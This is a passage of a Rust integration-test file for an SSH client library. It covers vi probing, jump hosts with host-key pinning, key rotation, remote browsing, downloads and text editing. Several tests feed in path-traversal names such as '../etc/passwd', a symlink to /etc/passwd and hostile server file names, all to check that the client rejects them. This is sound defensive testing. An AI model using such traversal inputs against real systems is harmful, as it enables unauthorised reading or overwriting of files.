        eprintln!("SKIP: needs /usr/bin/vim and no existing /usr/local/bin/vi");
        return;
    }
    let t = Timeouts::default();
    let probe = |u: &Up| {
        rt().block_on(async {
            let o = open_terminal_with(&u.server, &u.key, &[], 80, 24, t, OpenOptions { ensure_tracking: false, probe_vi: true, fix_vi: false }).await.unwrap();
            let v = o.vi;
            o.handle.close().await;
            v
        })
    };

    // (where `vi` is the traditional one, as on Arch, there is no other behaviour to tell apart)
    if probe(&u) != ViState::Ok {
        eprintln!("SKIP: this machine's own vi is Vi-compatible");
        return;
    }

    // A `vi` that behaves like Debian's default (vim-tiny with `set compatible` in the system vimrc):
    // Vi-compatible until the user has a ~/.vimrc, after which it follows that file.
    std::fs::write(
        shim,
        "#!/bin/sh\nif [ -e \"$HOME/.vimrc\" ]; then exec /usr/bin/vim -u \"$HOME/.vimrc\" \"$@\"; else exec /usr/bin/vim -C -u NONE \"$@\"; fi\n",
    )
    .unwrap();
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(shim, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let _restore = ViShim(shim.to_path_buf());
    assert_eq!(probe(&u), ViState::Compat, "Debian-style vi with no ~/.vimrc");

    let vimrc = home(&u).join(".vimrc");
    assert_eq!(rt().block_on(create_vimrc(&u.server, &u.key, &[], t)).unwrap(), VimrcOutcome::Created);
    assert_eq!(std::fs::read_to_string(&vimrc).unwrap(), ess_ssh::vimrc_text());
    use std::os::unix::fs::MetadataExt;
    assert_eq!(std::fs::metadata(&vimrc).unwrap().uid(), std::fs::metadata(&u.sshd.home).unwrap().uid(), "owned by the login user");
    assert_eq!(probe(&u), ViState::Ok, "the generated file really leaves compatible mode");
    assert_eq!(rt().block_on(create_vimrc(&u.server, &u.key, &[], t)).unwrap(), VimrcOutcome::AlreadyExists);

    // A user's edit is never destroyed by "undo".
    let ours = std::fs::read_to_string(&vimrc).unwrap();
    std::fs::write(&vimrc, format!("{ours}set number\n")).unwrap();
    assert_eq!(rt().block_on(remove_vimrc(&u.server, &u.key, &[], t)).unwrap(), VimrcOutcome::ChangedByUser);
    assert!(std::fs::read_to_string(&vimrc).unwrap().contains("set number"));

    // Untouched, it is removed again.
    std::fs::write(&vimrc, &ours).unwrap();
    assert_eq!(rt().block_on(remove_vimrc(&u.server, &u.key, &[], t)).unwrap(), VimrcOutcome::Removed);
    assert!(!vimrc.exists());
    assert_eq!(rt().block_on(remove_vimrc(&u.server, &u.key, &[], t)).unwrap(), VimrcOutcome::Absent);
    assert_eq!(probe(&u), ViState::Compat);

    // ---- automatic fix when a terminal opens (before the shell starts) ----
    let probe_fix = |u: &Up| {
        rt().block_on(async {
            let o = open_terminal_with(&u.server, &u.key, &[], 80, 24, t, OpenOptions { ensure_tracking: false, probe_vi: true, fix_vi: true })
                .await
                .unwrap();
            let v = o.vi;
            o.handle.close().await;
            v
        })
    };
    assert_eq!(probe_fix(&u), ViState::Fixed, "a Vi-compatible vi is repaired on connect");
    assert_eq!(std::fs::read_to_string(&vimrc).unwrap(), ess_ssh::vimrc_text());
    assert_eq!(probe_fix(&u), ViState::Ok, "next connect: already fine, nothing touched");

    // The user's own config is never replaced, even if vi is still Vi-compatible with it.
    std::fs::write(&vimrc, "set number\n").unwrap();
    assert_eq!(probe_fix(&u), ViState::Compat, "left alone and still reported");
    assert_eq!(std::fs::read_to_string(&vimrc).unwrap(), "set number\n");

    // Without the request the server is not modified at all.
    std::fs::remove_file(&vimrc).unwrap();
    assert_eq!(probe(&u), ViState::Compat);
    assert!(!vimrc.exists(), "probing alone never writes");

    // A server that cannot be written to: the repair fails quietly, the state stays Compat for the UI hint.
    sh(&format!("chown root:root {h} && chmod 755 {h}", h = u.sshd.home));
    assert_eq!(probe_fix(&u), ViState::Compat);
    assert!(!vimrc.exists());
    sh(&format!("chown {u}: {h}", u = u.sshd.user, h = u.sshd.home));
}

#[test]
fn the_vi_probe_is_off_unless_requested() {
    let Some(u) = up_fixture() else { return };
    rt().block_on(async {
        let o = open_terminal_with(&u.server, &u.key, &[], 80, 24, Timeouts::default(), OpenOptions::default()).await.unwrap();
        assert_eq!(o.vi, ViState::Skipped);
        o.handle.close().await;
    });
}

// ---- jump hosts -------------------------------------------------------------------------

/// A bastion and a target sshd (each with its own user and key) plus a vault describing them:
/// the target is reached *through* the bastion. `bastion_opts` is put in front of the bastion's
/// key in its authorized_keys; `bastion_conf` is appended to its sshd_config.
struct Jump {
    bastion: Sshd,
    target: Sshd,
    data: VaultData,
    bid: String,
    tid: String,
}

fn jump(bastion_opts: impl Fn(u16) -> Option<String>, bastion_conf: &str) -> Option<Jump> {
    let kt = generate_key("target", 1_700_000_000).unwrap();
    let kb = generate_key("bastion", 1_700_000_000).unwrap();
    let target = start_sshd(&kt.public_openssh)?;
    let line = authorized_line(&kb.public_openssh, bastion_opts(target.port).as_deref()).unwrap();
    let bastion = start_sshd_conf(&line, bastion_conf)?;
    let mut data = VaultData::default();
    let (kb_id, kt_id) = (data.add_key(kb), data.add_key(kt));
    let mut add = |name: &str, s: &Sshd, key: String| {
        let id = data
            .add_server(NewServer { name: name.into(), host: "127.0.0.1".into(), port: s.port, user: s.user.clone(), key_id: key, tags: vec![], authorized_options: None })
            .unwrap();
        let fp = rt().block_on(scan_host_key(&[], "127.0.0.1", s.port, Duration::from_secs(5))).unwrap().fingerprint;
        data.server_mut(&id).unwrap().host_key_fingerprint = Some(fp);
        id
    };
    let (bid, tid) = (add("bastion", &bastion, kb_id), add("target", &target, kt_id));
    data.set_via(&tid, Some(bid.clone())).unwrap();
    Some(Jump { bastion, target, data, bid, tid })
}

/// Newer distributions (Ubuntu 26.04) make the shell print terminal-integration marks (`ESC ] 3008 ; … ESC \`) around every
/// prompt and command: a terminal program hides them, a test that reads raw bytes has to drop them.
fn without_osc(s: &str) -> String {
    let mut out = String::new();
    let mut it = s.chars().peekable();
    while let Some(c) = it.next() {
        if c == '\u{1b}' && it.peek() == Some(&']') {
            // up to BEL or ESC \
            while let Some(d) = it.next() {
                if d == '\u{7}' || (d == '\u{1b}' && it.peek() == Some(&'\\')) {
                    if d == '\u{1b}' {
                        it.next();
                    }
                    break;
                }
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn whoami_via(j: &Jump, id: &str) -> Result<String, Error> {
    let server = j.data.server(id).unwrap().clone();
    let key = j.data.key(&server.key_id).unwrap().clone();
    let via = j.data.route_for(id).unwrap();
    rt().block_on(async {
        let o = open_terminal_with(&server, &key, &via, 80, 24, Timeouts::default(), OpenOptions::default()).await?;
        o.handle.write(b"echo ME=$(whoami); exit\n".to_vec()).await.unwrap();
        let mut rx = o.events;
        let mut out = String::new();
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        while std::time::Instant::now() < deadline {
            match tokio::time::timeout(Duration::from_secs(5), rx.recv()).await {
                Ok(Some(TerminalEvent::Data(d))) => {
                    out.push_str(&String::from_utf8_lossy(&d));
                    // The terminal echoes the command (`ME=$(whoami)`) and then prints the answer (`ME=user`)
                    // after a bare CR, so split on both line ends and skip the echo.
                    if let Some(l) = without_osc(&out).split(['\r', '\n']).find(|l| l.starts_with("ME=") && !l.contains('$') && l.len() > 3) {
                        return Ok(l.trim_start_matches("ME=").trim().to_string());
                    }
                }
                Ok(Some(_)) => {}
                _ => break,
            }
        }
        Err(Error::Remote(format!("no answer, saw: {out}")))
    })
}

#[test]
fn terminal_through_a_jump_host_reaches_the_target() {
    // The bastion only lets this key tunnel to the target's port and gives it no shell.
    let Some(j) = jump(|port| Some(format!("no-pty,no-X11-forwarding,no-agent-forwarding,permitopen=\"127.0.0.1:{port}\"")), "") else { return };
    assert_eq!(whoami_via(&j, &j.tid).unwrap(), j.target.user, "the shell must be the TARGET's user");
}

#[test]
fn host_key_scan_through_a_jump_host_sees_the_target_not_the_bastion() {
    let Some(j) = jump(|_| None, "") else { return };
    let via = j.data.route_for(&j.tid).unwrap();
    let direct = rt().block_on(scan_host_key(&[], "127.0.0.1", j.target.port, Duration::from_secs(5))).unwrap();
    let tunnelled = rt().block_on(scan_host_key(&via, "127.0.0.1", j.target.port, Duration::from_secs(5))).unwrap();
    assert_eq!(direct, tunnelled);
    let bastion = rt().block_on(scan_host_key(&[], "127.0.0.1", j.bastion.port, Duration::from_secs(5))).unwrap();
    assert_ne!(tunnelled.fingerprint, bastion.fingerprint);
}

#[test]
fn a_jump_host_that_forbids_forwarding_gives_a_clear_error() {
    let Some(j) = jump(|_| None, "AllowTcpForwarding no") else { return };
    let err = whoami_via(&j, &j.tid).unwrap_err().to_string();
    assert!(err.contains("경유 서버 'bastion'") && err.contains("열어 주지 않았습니다"), "{err}");
}

#[test]
fn permitopen_on_the_jump_host_limits_where_the_key_can_go() {
    // Only some OTHER port is allowed: the tunnel to the target must be refused by the bastion.
    let Some(j) = jump(|port| Some(format!("no-pty,no-X11-forwarding,no-agent-forwarding,permitopen=\"127.0.0.1:{}\"", port.wrapping_add(1))), "") else { return };
    let err = whoami_via(&j, &j.tid).unwrap_err().to_string();
    assert!(err.contains("열어 주지 않았습니다"), "{err}");
}

#[test]
fn each_leg_checks_its_own_host_key_and_names_the_culprit() {
    let Some(mut j) = jump(|_| None, "") else { return };
    let good = j.data.server(&j.tid).unwrap().host_key_fingerprint.clone();
    // target leg: pinned fingerprint no longer matches
    j.data.server_mut(&j.tid).unwrap().host_key_fingerprint = Some("SHA256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA".into());
    let err = whoami_via(&j, &j.tid).unwrap_err();
    assert!(matches!(&err, Error::HostKey(m) if m.contains("CHANGED") && m.contains("target") && !m.contains("경유")), "{err}");
    // jump host leg
    j.data.server_mut(&j.tid).unwrap().host_key_fingerprint = good;
    j.data.server_mut(&j.bid).unwrap().host_key_fingerprint = Some("SHA256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA".into());
    let err = whoami_via(&j, &j.tid).unwrap_err();
    assert!(matches!(&err, Error::HostKey(m) if m.contains("경유 서버 'bastion'") && m.contains("CHANGED")), "{err}");
    // an untrusted jump host is refused outright
    j.data.server_mut(&j.bid).unwrap().host_key_fingerprint = None;
    let err = whoami_via(&j, &j.tid).unwrap_err();
    assert!(matches!(&err, Error::HostKey(m) if m.contains("경유 서버 'bastion'") && m.contains("not trusted")), "{err}");
}

#[test]
fn upload_through_a_jump_host() {
    let Some(j) = jump(|_| None, "") else { return };
    let dir = tempfile::tempdir().unwrap();
    let f = dir.path().join("hello.txt");
    std::fs::write(&f, b"through the tunnel").unwrap();
    let plan = plan_local(&[f]).unwrap();
    let server = j.data.server(&j.tid).unwrap().clone();
    let key = j.data.key(&server.key_id).unwrap().clone();
    let via = j.data.route_for(&j.tid).unwrap();
    let cancel = AtomicBool::new(false);
    let r = rt().block_on(upload(&server, &key, &via, &req(&plan, "~", Overwrite::Skip), &cancel, &mut |_| {})).unwrap();
    assert_eq!(r.uploaded, 1, "{r:?}");
    assert_eq!(std::fs::read(format!("{}/hello.txt", j.target.home)).unwrap(), b"through the tunnel");
    assert!(!Path::new(&format!("{}/hello.txt", j.bastion.home)).exists(), "must not land on the bastion");
}

#[test]
fn rotation_through_a_jump_host_rotates_both_and_keeps_access() {
    // Both servers use the SAME key, so rotating it must also move the jump host's own login
    // without cutting the way to the target on the way.
    let k = generate_key("shared", 1_700_000_000).unwrap();
    let Some(target) = start_sshd(&k.public_openssh) else { return };
    let Some(bastion) = start_sshd(&k.public_openssh) else { return };
    let mut data = VaultData::default();
    let kid = data.add_key(k);
    let mut add = |name: &str, s: &Sshd| {
        let id = data
            .add_server(NewServer { name: name.into(), host: "127.0.0.1".into(), port: s.port, user: s.user.clone(), key_id: kid.clone(), tags: vec![], authorized_options: None })
            .unwrap();
        let fp = rt().block_on(scan_host_key(&[], "127.0.0.1", s.port, Duration::from_secs(5))).unwrap().fingerprint;
        data.server_mut(&id).unwrap().host_key_fingerprint = Some(fp);
        id
    };
    let (bid, tid) = (add("bastion", &bastion), add("target", &target));
    data.set_via(&tid, Some(bid.clone())).unwrap();
    let old_blob = key_blob(&data.key(&kid).unwrap().public_openssh).unwrap();

    let exec = SshExecutor::new(Timeouts::default()).unwrap();
    let report = rotate_key(&mut data, &kid, &exec, &RotateOptions::new(1_800_000_000), &mut |_| Ok(())).unwrap();
    assert!(report.is_clean(), "{report:#?}");
    assert_eq!(report.rotated(), 2);

    let new_id = report.new_key_id.unwrap();
    let new_blob = key_blob(&data.key(&new_id).unwrap().public_openssh).unwrap();
    for s in [&bastion, &target] {
        let f = authorized(s);
        assert!(f.contains(&new_blob) && !f.contains(&old_blob), "{f}");
    }
    // Everything still works with the new keys, through the tunnel.
    let j = Jump { bastion, target, data, bid, tid: tid.clone() };
    assert_eq!(whoami_via(&j, &tid).unwrap(), j.target.user);
}

// ---- folder browsing and download -----------------------------------------------------------

fn browser(u: &Up, rt: &tokio::runtime::Runtime) -> Browser {
    rt.block_on(Browser::open(&u.server, &u.key, &[], Timeouts::default())).unwrap()
}

fn dl(u: &Up, dir: &str, names: &[&str], local: &Path, policy: Overwrite) -> (DownloadReport, Vec<Progress>) {
    let names: Vec<String> = names.iter().map(|n| n.to_string()).collect();
    let mut seen = vec![];
    let cancel = AtomicBool::new(false);
    let r = rt()
        .block_on(download(&u.server, &u.key, &[], &DownloadRequest { dir, names: &names, local_dir: local, policy, timeouts: Timeouts::default() }, &cancel, &mut |p| seen.push(p.clone())))
        .unwrap();
    (r, seen)
}

#[test]
fn browsing_lists_folders_first_resolves_paths_and_never_confuses_links() {
    let Some(u) = up_fixture() else { return };
    let rt = rt();
    let h = &u.sshd.home;
    sh(&format!(
        "cd {h} && mkdir -p zeta alpha/inner && echo hi > Beta.txt && echo x > apple.txt && ln -s alpha linkdir && ln -s apple.txt linkfile && chown -R {user}: {h}",
        user = u.sshd.user
    ));
    let b = browser(&u, &rt);
    assert_eq!(b.home(), *h);

    let l = rt.block_on(b.list("~")).unwrap();
    assert_eq!(l.path, *h);
    let names: Vec<_> = l.entries.iter().map(|e| (e.name.as_str(), e.is_dir)).collect();
    // folders first (a link to a folder counts as a folder), then files, case-insensitive order
    let pos = |n: &str| names.iter().position(|(x, _)| *x == n).unwrap();
    assert!(pos("alpha") < pos("linkdir") && pos("linkdir") < pos("zeta") && pos("zeta") < pos("apple.txt"), "{names:?}");
    assert!(pos("apple.txt") < pos("Beta.txt") && pos("Beta.txt") < pos("linkfile"), "{names:?}");
    assert!(l.entries.iter().find(|e| e.name == "linkdir").unwrap().is_symlink);
    assert!(!l.entries.iter().find(|e| e.name == "linkfile").unwrap().is_dir);
    assert_eq!(l.entries.iter().find(|e| e.name == "Beta.txt").unwrap().size, 3);
    assert!(l.entries.iter().find(|e| e.name == "Beta.txt").unwrap().modified.is_some());

    // the same folder by different spellings; a link resolves to its target; ".." climbs
    assert_eq!(rt.block_on(b.list("alpha")).unwrap().path, format!("{h}/alpha"));
    assert_eq!(rt.block_on(b.list(&format!("{h}/alpha/inner"))).unwrap().path, format!("{h}/alpha/inner"));
    assert_eq!(rt.block_on(b.list("linkdir")).unwrap().path, format!("{h}/alpha"));
    assert_eq!(rt.block_on(b.list(&format!("{h}/alpha/.."))).unwrap().path, *h);
    assert!(rt.block_on(b.list("nope")).is_err());
    assert!(rt.block_on(b.list(&format!("{h}/Beta.txt"))).is_err(), "a file is not a folder");
    rt.block_on(b.close());
}

#[test]
fn mkdir_rename_and_remove_are_careful() {
    let Some(u) = up_fixture() else { return };
    let rt = rt();
    let h = u.sshd.home.clone();
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(outside.path().join("precious.txt"), "keep me").unwrap();
    std::fs::set_permissions(outside.path(), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    std::fs::set_permissions(outside.path().join("precious.txt"), std::os::unix::fs::PermissionsExt::from_mode(0o644)).unwrap();
    let b = browser(&u, &rt);

    rt.block_on(b.mkdir(&h, "new dir")).unwrap();
    assert!(Path::new(&format!("{h}/new dir")).is_dir());
    assert!(rt.block_on(b.mkdir(&h, "new dir")).is_err(), "no silent reuse of an existing name");
    for bad in ["", ".", "..", "a/b", "a\\b", "x\nname"] {
        assert!(rt.block_on(b.mkdir(&h, bad)).is_err(), "{bad:?}");
    }

    std::fs::write(format!("{h}/a.txt"), "a").unwrap();
    std::fs::write(format!("{h}/b.txt"), "b").unwrap();
    sh(&format!("chown -R {}: {h}", u.sshd.user));
    rt.block_on(b.rename(&h, "a.txt", "renamed.txt")).unwrap();
    assert!(Path::new(&format!("{h}/renamed.txt")).exists() && !Path::new(&format!("{h}/a.txt")).exists());
    assert!(rt.block_on(b.rename(&h, "renamed.txt", "b.txt")).is_err(), "never overwrites");
    assert_eq!(std::fs::read_to_string(format!("{h}/b.txt")).unwrap(), "b");
    assert!(rt.block_on(b.rename(&h, "renamed.txt", "../escape")).is_err());

    // a folder with files, a nested folder and a symlink pointing OUTSIDE it
    sh(&format!(
        "mkdir -p {h}/tree/sub && echo 1 > {h}/tree/f1 && echo 2 > {h}/tree/sub/f2 && ln -s {o} {h}/tree/outlink && ln -s {o}/precious.txt {h}/tree/filelink && chown -R {u}: {h}",
        o = outside.path().display(), u = u.sshd.user
    ));
    let n = rt.block_on(b.remove(&h, "tree")).unwrap();
    assert!(n >= 6, "{n}");
    assert!(!Path::new(&format!("{h}/tree")).exists());
    assert_eq!(std::fs::read_to_string(outside.path().join("precious.txt")).unwrap(), "keep me", "a symlink must be removed, never followed");

    // the login folder and its ancestors are refused, as are bad names
    let parent = Path::new(&h).parent().unwrap().to_str().unwrap().to_string();
    let hname = Path::new(&h).file_name().unwrap().to_str().unwrap().to_string();
    assert!(rt.block_on(b.remove(&parent, &hname)).is_err());
    assert!(rt.block_on(b.remove("/", "home")).is_err());
    assert!(rt.block_on(b.remove(&h, "..")).is_err());
    assert!(Path::new(&h).is_dir());
    rt.block_on(b.close());
}

#[test]
fn download_copies_files_and_folders_and_skips_what_exists() {
    let Some(u) = up_fixture() else { return };
    let h = &u.sshd.home;
    sh(&format!(
        "mkdir -p {h}/proj/src/deep {h}/proj/empty && printf 'one' > {h}/proj/a.txt && printf 'two!' > {h}/proj/src/deep/b.bin && printf 'solo' > {h}/solo.txt && ln -s /etc/passwd {h}/proj/link && chown -R {u}: {h}",
        u = u.sshd.user
    ));
    let local = tempfile::tempdir().unwrap();
    let (r, seen) = dl(&u, h, &["proj", "solo.txt"], local.path(), Overwrite::Skip);
    assert_eq!((r.downloaded, r.skipped_existing, r.failed.len()), (3, 0, 0), "{r:?}");
    assert_eq!(r.bytes, 3 + 4 + 4);
    assert_eq!(std::fs::read(local.path().join("proj/a.txt")).unwrap(), b"one");
    assert_eq!(std::fs::read(local.path().join("proj/src/deep/b.bin")).unwrap(), b"two!");
    assert_eq!(std::fs::read(local.path().join("solo.txt")).unwrap(), b"solo");
    assert!(local.path().join("proj/empty").is_dir(), "empty folders are kept");
    assert!(!local.path().join("proj/link").exists(), "symlinks are not followed or copied");
    assert!(r.left_out.iter().any(|l| l.contains("link") && l.contains("symlink")), "{:?}", r.left_out);
    let last = seen.last().unwrap();
    assert_eq!((last.bytes_done, last.bytes_total, last.files_done, last.files_total), (11, 11, 3, 3));

    // no temp files left behind
    fn all_files(p: &Path, out: &mut Vec<String>) {
        for e in std::fs::read_dir(p).unwrap() {
            let e = e.unwrap();
            if e.path().is_dir() { all_files(&e.path(), out) } else { out.push(e.file_name().to_string_lossy().into_owned()) }
        }
    }
    let mut names = vec![];
    all_files(local.path(), &mut names);
    assert!(names.iter().all(|n| !n.contains("ess-part")), "{names:?}");

    // second time: everything exists -> skipped, local edits survive; replace overwrites
    std::fs::write(local.path().join("solo.txt"), "EDITED").unwrap();
    let (r2, _) = dl(&u, h, &["solo.txt"], local.path(), Overwrite::Skip);
    assert_eq!((r2.downloaded, r2.skipped_existing), (0, 1));
    assert_eq!(std::fs::read(local.path().join("solo.txt")).unwrap(), b"EDITED");
    let (r3, _) = dl(&u, h, &["solo.txt"], local.path(), Overwrite::Replace);
    assert_eq!((r3.downloaded, r3.skipped_existing), (1, 0));
    assert_eq!(std::fs::read(local.path().join("solo.txt")).unwrap(), b"solo");
}

#[test]
fn a_hostile_server_cannot_pick_local_file_names() {
    let Some(u) = up_fixture() else { return };
    let h = &u.sshd.home;
    // names that would be dangerous or invalid as local paths on Windows/Linux
    sh(&format!(
        "cd {h} && mkdir evil && cd evil && printf x > 'a:stream' && printf x > CON && printf x > 'trail.' && printf x > 'q?' && printf x > ok.txt && chown -R {u}: {h}",
        u = u.sshd.user
    ));
    let local = tempfile::tempdir().unwrap();
    let (r, _) = dl(&u, h, &["evil"], local.path(), Overwrite::Skip);
    assert_eq!(r.downloaded, 1, "{r:?}");
    let got: Vec<_> = std::fs::read_dir(local.path().join("evil")).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).collect();
    assert_eq!(got, ["ok.txt"], "{got:?}");
    assert_eq!(r.left_out.len(), 4, "{:?}", r.left_out);
    // asking for a bad name directly is refused without touching the disk
    let (r2, _) = dl(&u, h, &["../etc"], local.path(), Overwrite::Skip);
    assert_eq!(r2.downloaded, 0);
    assert!(r2.left_out.iter().any(|l| l.contains("cannot be saved")), "{:?}", r2.left_out);
    assert!(!local.path().parent().unwrap().join("etc").exists());
}

#[test]
fn download_cancel_leaves_no_half_file_under_the_real_name_and_a_missing_destination_is_refused() {
    let Some(u) = up_fixture() else { return };
    let h = &u.sshd.home;
    sh(&format!("head -c 3000000 /dev/zero > {h}/big.bin && chown {u}: {h}/big.bin", u = u.sshd.user));
    let local = tempfile::tempdir().unwrap();
    let cancel = AtomicBool::new(false);
    let names = vec!["big.bin".to_string()];
    let r = rt()
        .block_on(download(&u.server, &u.key, &[], &DownloadRequest { dir: h, names: &names, local_dir: local.path(), policy: Overwrite::Skip, timeouts: Timeouts::default() }, &cancel, &mut |p| {
            if p.bytes_done > 0 { cancel.store(true, Ordering::Relaxed); }
        }))
        .unwrap();
    assert!(r.cancelled, "{r:?}");
    assert!(!local.path().join("big.bin").exists(), "the real name must not exist");
    let mut left: Vec<_> = std::fs::read_dir(local.path()).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).collect();
    left.sort();
    assert_eq!(left, [".big.bin.ess-part", ".big.bin.ess-part.json"], "kept for the next attempt");
    assert_eq!(r.kept_partial, ["big.bin"]);

    let gone = local.path().join("does-not-exist");
    let res = rt().block_on(download(&u.server, &u.key, &[], &DownloadRequest { dir: h, names: &names, local_dir: &gone, policy: Overwrite::Skip, timeouts: Timeouts::default() }, &AtomicBool::new(false), &mut |_| {}));
    assert!(res.is_err());
}

#[test]
fn browsing_and_download_work_through_a_jump_host() {
    let Some(j) = jump(|_| None, "") else { return };
    let rt = rt();
    std::fs::write(format!("{}/inside.txt", j.target.home), "via tunnel").unwrap();
    sh(&format!("chown {}: {}/inside.txt", j.target.user, j.target.home));
    let server = j.data.server(&j.tid).unwrap().clone();
    let key = j.data.key(&server.key_id).unwrap().clone();
    let via = j.data.route_for(&j.tid).unwrap();
    let b = rt.block_on(Browser::open(&server, &key, &via, Timeouts::default())).unwrap();
    let l = rt.block_on(b.list("~")).unwrap();
    assert!(l.entries.iter().any(|e| e.name == "inside.txt"), "{l:?}");
    rt.block_on(b.close());
    let local = tempfile::tempdir().unwrap();
    let names = vec!["inside.txt".to_string()];
    let r = rt
        .block_on(download(&server, &key, &via, &DownloadRequest { dir: &j.target.home, names: &names, local_dir: local.path(), policy: Overwrite::Skip, timeouts: Timeouts::default() }, &AtomicBool::new(false), &mut |_| {}))
        .unwrap();
    assert_eq!(r.downloaded, 1);
    assert_eq!(std::fs::read(local.path().join("inside.txt")).unwrap(), b"via tunnel");
}


// ---- permissions / owners, the text editor backend, and search ---------------------------------

fn seen(t: &ess_ssh::TextFile) -> Seen {
    Seen { size: t.size, mtime: t.mtime }
}

#[test]
fn listing_shows_permissions_and_owner_names() {
    let Some(u) = up_fixture() else { return };
    let rt = rt();
    let h = &u.sshd.home;
    sh(&format!("cd {h} && echo s > secret.txt && chmod 640 secret.txt && mkdir pub && chmod 755 pub && chown -R {user}: {h} && echo r > rootonly && chmod 600 rootonly && chown root:root rootonly && echo r > rootread && chmod 644 rootread && chown root:root rootread && ln -s rootonly lnk", user = u.sshd.user));
    let b = browser(&u, &rt);
    let l = rt.block_on(b.list("~")).unwrap();
    // what this login may do, worked out from `id` on the server (the test login is not root)
    let acc = |n: &str| l.entries.iter().find(|e| e.name == n).unwrap().access;
    assert_eq!(acc("secret.txt"), Some(ess_ssh::Access::Full));
    assert_eq!(acc("pub"), Some(ess_ssh::Access::Full));
    assert_eq!(acc("rootonly"), Some(ess_ssh::Access::None));
    assert_eq!(acc("rootread"), Some(ess_ssh::Access::Read));
    assert_eq!(acc("lnk"), None, "links are not judged");
    let f = l.entries.iter().find(|e| e.name == "secret.txt").unwrap();
    assert_eq!(f.mode, Some(0o640));
    assert!(f.uid.is_some() && f.gid.is_some());
    // names come from `getent` on the server
    assert_eq!(f.owner.as_deref(), Some(u.sshd.user.as_str()), "{f:?}");
    assert!(f.group.is_some(), "{f:?}");
    assert_eq!(l.entries.iter().find(|e| e.name == "pub").unwrap().mode, Some(0o755));
    rt.block_on(b.close());
}

#[test]
fn text_files_are_read_and_saved_carefully() {
    use std::os::unix::fs::{MetadataExt, PermissionsExt};
    let Some(u) = up_fixture() else { return };
    let rt = rt();
    let h = &u.sshd.home;
    sh(&format!("cd {h} && printf 'x=1\\ny=2\\n' > a.conf && chmod 600 a.conf && printf 'a\\r\\nb\\r\\n' > win.txt && printf 'a\\r\\nb\\n' > mixed.txt && printf 'a\\0b' > bin.dat && printf '\\377\\376x' > latin.txt && head -c 3000000 /dev/zero | tr '\\0' a > big.txt && mkfifo pipe && printf 'ro' > ro.txt && chmod 444 ro.txt && mkdir folder && ln -s a.conf lnk && chown -R {user}: {h}", user = u.sshd.user));
    let b = browser(&u, &rt);

    // reading
    let t = rt.block_on(b.read_text(h, "a.conf")).unwrap();
    assert_eq!((t.content.as_str(), t.crlf, t.mixed_eol, t.readonly), ("x=1\ny=2\n", false, false, false));
    assert_eq!(t.mode, Some(0o600));
    let w = rt.block_on(b.read_text(h, "win.txt")).unwrap();
    assert!(w.crlf && !w.mixed_eol && w.content == "a\nb\n", "{w:?}");
    let m = rt.block_on(b.read_text(h, "mixed.txt")).unwrap();
    assert!(!m.crlf && m.mixed_eol, "{m:?}");
    for bad in ["bin.dat", "latin.txt", "big.txt", "pipe", "folder", "nope", "../etc/passwd", "a/b"] {
        assert!(rt.block_on(b.read_text(h, bad)).is_err(), "{bad} must not open");
    }
    assert!(rt.block_on(b.read_text(h, "ro.txt")).unwrap().readonly);

    // saving keeps owner and mode, and the content really changes
    let before = std::fs::metadata(format!("{h}/a.conf")).unwrap();
    let r = rt.block_on(b.write_text(&SaveRequest { dir: h, name: "a.conf", content: "x=1\ny=3\nz=4\n", seen: seen(&t), crlf: false, force: false, backup: false })).unwrap();
    assert!(r.saved && !r.conflict && r.backup.is_none());
    assert_eq!(std::fs::read_to_string(format!("{h}/a.conf")).unwrap(), "x=1\ny=3\nz=4\n");
    let after = std::fs::metadata(format!("{h}/a.conf")).unwrap();
    assert_eq!((after.uid(), after.gid(), after.mode() & 0o7777, after.ino()), (before.uid(), before.gid(), 0o600, before.ino()), "rewritten in place");

    // a change on the server since it was opened is a conflict; nothing is written until forced
    let t2 = rt.block_on(b.read_text(h, "a.conf")).unwrap();
    sh(&format!("sleep 1.1; printf 'changed elsewhere\\n' > {h}/a.conf"));
    let c = rt.block_on(b.write_text(&SaveRequest { dir: h, name: "a.conf", content: "mine\n", seen: seen(&t2), crlf: false, force: false, backup: false })).unwrap();
    assert!(!c.saved && c.conflict);
    assert_eq!(std::fs::read_to_string(format!("{h}/a.conf")).unwrap(), "changed elsewhere\n");
    let r = rt.block_on(b.write_text(&SaveRequest { dir: h, name: "a.conf", content: "mine\n", seen: seen(&t2), crlf: false, force: true, backup: true })).unwrap();
    assert!(r.saved && r.backup.as_deref() == Some("a.conf.ess-bak"), "{r:?}");
    assert_eq!(std::fs::read_to_string(format!("{h}/a.conf.ess-bak")).unwrap(), "changed elsewhere\n", "the backup holds what was overwritten");
    assert_eq!(std::fs::metadata(format!("{h}/a.conf.ess-bak")).unwrap().permissions().mode() & 0o777, 0o600, "a secret's backup is as private as the original");

    // CRLF files get their CRLF back; a second save replaces the backup
    let w = rt.block_on(b.read_text(h, "win.txt")).unwrap();
    rt.block_on(b.write_text(&SaveRequest { dir: h, name: "win.txt", content: "a\nb\nc\n", seen: seen(&w), crlf: true, force: false, backup: true })).unwrap();
    assert_eq!(std::fs::read(format!("{h}/win.txt")).unwrap(), b"a\r\nb\r\nc\r\n");
    let w2 = rt.block_on(b.read_text(h, "win.txt")).unwrap();
    rt.block_on(b.write_text(&SaveRequest { dir: h, name: "win.txt", content: "d\n", seen: seen(&w2), crlf: true, force: false, backup: true })).unwrap();
    assert_eq!(std::fs::read(format!("{h}/win.txt.ess-bak")).unwrap(), b"a\r\nb\r\nc\r\n");

    // a read-only file, odd names and a missing file are refused
    let ro = rt.block_on(b.read_text(h, "ro.txt")).unwrap();
    assert!(rt.block_on(b.write_text(&SaveRequest { dir: h, name: "ro.txt", content: "no", seen: seen(&ro), crlf: false, force: false, backup: false })).is_err());
    assert_eq!(std::fs::read_to_string(format!("{h}/ro.txt")).unwrap(), "ro");
    assert!(rt.block_on(b.write_text(&SaveRequest { dir: h, name: "../x", content: "x", seen: seen(&ro), crlf: false, force: true, backup: false })).is_err());
